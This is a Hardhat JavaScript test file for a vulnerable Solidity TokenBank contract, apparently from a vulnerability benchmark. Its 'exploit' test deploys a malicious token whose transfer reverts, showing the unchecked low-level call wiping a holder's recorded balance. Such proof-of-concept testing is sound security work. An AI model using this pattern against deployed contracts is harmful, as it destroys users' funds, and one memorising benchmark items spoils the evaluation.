const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers } = require("hardhat");

const ARTIFACT = path.join(
  __dirname,
  "../../artifacts/contracts/dataset/unchecked_low_level_calls/0x627fa62ccbb1c1b04ffaecd72a53e37fc0e17839.sol/TokenBank.json"
);

describe("TokenBank unchecked low-level call", function () {
  async function deployBank() {
    const json = JSON.parse(fs.readFileSync(ARTIFACT));
    const F = await ethers.getContractFactory(json.abi, json.bytecode);
    const bank = await F.deploy();
    await bank.waitForDeployment();
    await (await bank.initTokenBank()).wait();
    return bank;
  }

  it("functional check", async function () {
    const [owner, user] = await ethers.getSigners();
    const bank = await deployBank();
    const bankAddr = await bank.getAddress();

    // Honest user deposits (must be > MinDeposit = 1 ether).
    const deposit = ethers.parseEther("2");
    await (await user.sendTransaction({ to: bankAddr, value: deposit })).wait();

    expect(await bank.Holders(user.address)).to.equal(deposit);
    expect(await ethers.provider.getBalance(bankAddr)).to.equal(deposit);

    // Owner returns the user's ether to them.
    const before = await ethers.provider.getBalance(user.address);
    await (await bank.connect(owner).WithdrawToHolder(user.address, deposit)).wait();
    const after = await ethers.provider.getBalance(user.address);

    expect(after - before).to.equal(deposit);
    expect(await bank.Holders(user.address)).to.equal(0n);
    expect(await ethers.provider.getBalance(bankAddr)).to.equal(0n);
  });

  it("exploit", async function () {
    const [owner, holder] = await ethers.getSigners();
    const bank = await deployBank();
    const bankAddr = await bank.getAddress();

    // A holder has a recorded balance.
    const deposit = ethers.parseEther("2");
    await (await holder.sendTransaction({ to: bankAddr, value: deposit })).wait();
    expect(await bank.Holders(holder.address)).to.equal(deposit);

    // Deploy the malicious token whose transfer() reverts.
    const Mal = await ethers.getContractFactory(
      "contracts/llm/0x627fa62ccbb1c1b04ffaecd72a53e37fc0e17839_attack.sol:MaliciousToken"
    );
    const mal = await Mal.deploy();
    await mal.waitForDeployment();
    const malAddr = await mal.getAddress();

    // On the vulnerable contract this succeeds: the holder's balance is
    // zeroed before the unchecked token.call, whose failure is ignored.
    await (await bank
      .connect(owner)
      .WitdrawTokenToHolder(holder.address, malAddr, deposit)).wait();

    // Exploit succeeded: holder's recorded funds destroyed although the
    // token transfer failed. A fix (require on the call) makes the whole
    // tx revert, leaving the balance intact -> this assertion then fails.
    expect(await bank.Holders(holder.address)).to.equal(0n);
  });
});
